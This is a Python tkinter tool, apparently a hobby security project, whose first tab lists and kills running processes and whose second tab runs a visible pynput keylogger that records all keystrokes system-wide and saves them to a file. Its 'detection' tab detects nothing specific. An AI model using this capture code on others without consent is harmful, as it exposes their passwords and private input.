import tkinter as tk
from tkinter import ttk, messagebox
import psutil
import os
from pynput import keyboard
from datetime import datetime
import threading

class VKDDSApp:
    def __init__(self, root):
        self.root = root
        self.root.title("VKDDS - Keylogger Detection & Recorder")
        self.root.geometry("950x600")
        self.root.configure(bg="#1e1e1e")

        # Treeview Dark Theme
        style = ttk.Style()
        style.theme_use("default")

        style.configure(
            "Treeview",
            background="#1e1e1e",
            foreground="white",
            fieldbackground="#1e1e1e",
            rowheight=25,
            font=("Consolas", 10)
        )

        style.map("Treeview", background=[("selected", "#444444")])

        # Notebook (tabs)
        self.tab_control = ttk.Notebook(root)
        self.tab_control.pack(expand=1, fill="both")

        # Tabs
        self.detection_tab = tk.Frame(self.tab_control, bg="#1e1e1e")
        self.recorder_tab = tk.Frame(self.tab_control, bg="#1e1e1e")

        self.tab_control.add(self.detection_tab, text="Detection Dashboard")
        self.tab_control.add(self.recorder_tab, text="Keylogger Recorder")

        # Build Tabs
        self.build_detection_tab()
        self.build_recorder_tab()

    # ---------------- Tab 1: Detection Dashboard ----------------
    def build_detection_tab(self):
        # Table (Treeview)
        columns = ("PID", "Name", "Executable", "Command Line")
        self.tree = ttk.Treeview(
            self.detection_tab,
            columns=columns,
            show="headings",
            height=20
        )

        # Define column headings
        self.tree.heading("PID", text="PID")
        self.tree.heading("Name", text="Name")
        self.tree.heading("Executable", text="Executable")
        self.tree.heading("Command Line", text="Command Line")

        # Column width
        self.tree.column("PID", width=80, anchor="center")
        self.tree.column("Name", width=120, anchor="w")
        self.tree.column("Executable", width=300, anchor="w")
        self.tree.column("Command Line", width=350, anchor="w")

        self.tree.pack(fill="both", expand=True, padx=10, pady=10)

        # Kill Button
        self.kill_btn = tk.Button(
            self.detection_tab,
            text="Kill Selected",
            command=self.kill_selected,
            width=15, height=1
        )
        self.kill_btn.pack(pady=5)

        # Status Bar
        self.status_label = tk.Label(
            self.detection_tab,
            text="Status: Scanning...",
            anchor="w", bg="#1e1e1e", fg="cyan"
        )
        self.status_label.pack(fill="x", side="bottom")

        # Start scanning processes
        self.scan_processes()

    def scan_processes(self):
            # Clear old items
            for item in self.tree.get_children():
                self.tree.delete(item)

            try:
                for proc in psutil.process_iter(attrs=["pid", "name", "exe", "cmdline"]):
                    try:
                        pid = proc.info.get("pid", "")
                        name = proc.info.get("name", "")
                        exe = proc.info.get("exe", "")
                        cmdline = proc.info.get("cmdline", "")

                        # Ensure cmdline is always a string
                        if isinstance(cmdline, list):
                            cmdline = " ".join(cmdline)
                        elif not isinstance(cmdline, str):
                            cmdline = str(cmdline)

                        self.tree.insert("", "end", values=(pid, name, exe, cmdline))

                    except (psutil.AccessDenied, psutil.ZombieProcess, psutil.NoSuchProcess, PermissionError):
                        # Skip processes we can't access
                        continue

            except Exception as e:
                print(f"[!] Error scanning processes: {e}")

            # Rescan every 5 seconds
            self.root.after(5000, self.scan_processes)

    def kill_selected(self):
        selected = self.tree.selection()
        if not selected:
            messagebox.showwarning("Warning", "No process selected!")
            return
        for item in selected:
            pid = self.tree.item(item, "values")[0]
            try:
                psutil.Process(int(pid)).terminate()
                messagebox.showinfo("Success", f"Process {pid} killed successfully.")
            except Exception as e:
                messagebox.showerror("Error", f"Could not kill process {pid}\n{e}")

    # ---------------- Tab 2: Keylogger Recorder ----------------
    def build_recorder_tab(self):
        self.log_display = tk.Text(
            self.recorder_tab,
            width=100, height=25,
            bg="#1e1e1e", fg="#00ffcc",
            font=("Consolas", 11),
            insertbackground="white"
        )
        self.log_display.pack(padx=10, pady=10, fill="both", expand=True)

        btn_frame = tk.Frame(self.recorder_tab, bg="#1e1e1e")
        btn_frame.pack(pady=10)

        self.start_btn = tk.Button(btn_frame, text="Start Keylogger", width=15, command=self.start_keylogger)
        self.start_btn.grid(row=0, column=0, padx=10)

        self.save_btn = tk.Button(btn_frame, text="Save Log to File", width=15, command=self.save_log)
        self.save_btn.grid(row=0, column=1, padx=10)

        self.status_label2 = tk.Label(self.recorder_tab, text="", fg="cyan", bg="#1e1e1e", font=("Arial", 10))
        self.status_label2.pack()

        self.listener = None
        self.log_data = []

    def start_keylogger(self):
        if self.listener and self.listener.running:
            messagebox.showinfo("Info", "Keylogger already running!")
            return

        def on_press(key):
            try:
                k = key.char
            except AttributeError:
                k = str(key)

            log_entry = f"[{datetime.now().strftime('%H:%M:%S')}] {k}\n"
            self.log_data.append(log_entry)
            self.log_display.insert(tk.END, log_entry)
            self.log_display.see(tk.END)

        self.listener = keyboard.Listener(on_press=on_press)
        t = threading.Thread(target=self.listener.start, daemon=True)
        t.start()
        self.status_label2.config(text="✓ Keylogger started")

    def save_log(self):
        if not self.log_data:
            messagebox.showwarning("Warning", "No logs to save!")
            return
        filename = "saved_keylog.txt"
        with open(filename, "w", encoding="utf-8") as f:
            f.writelines(self.log_data)
        self.status_label2.config(text=f"✓ Log saved to '{filename}'")


# ---------------- Main Run ----------------
if __name__ == "__main__":
    root = tk.Tk()
    app = VKDDSApp(root)
    root.mainloop()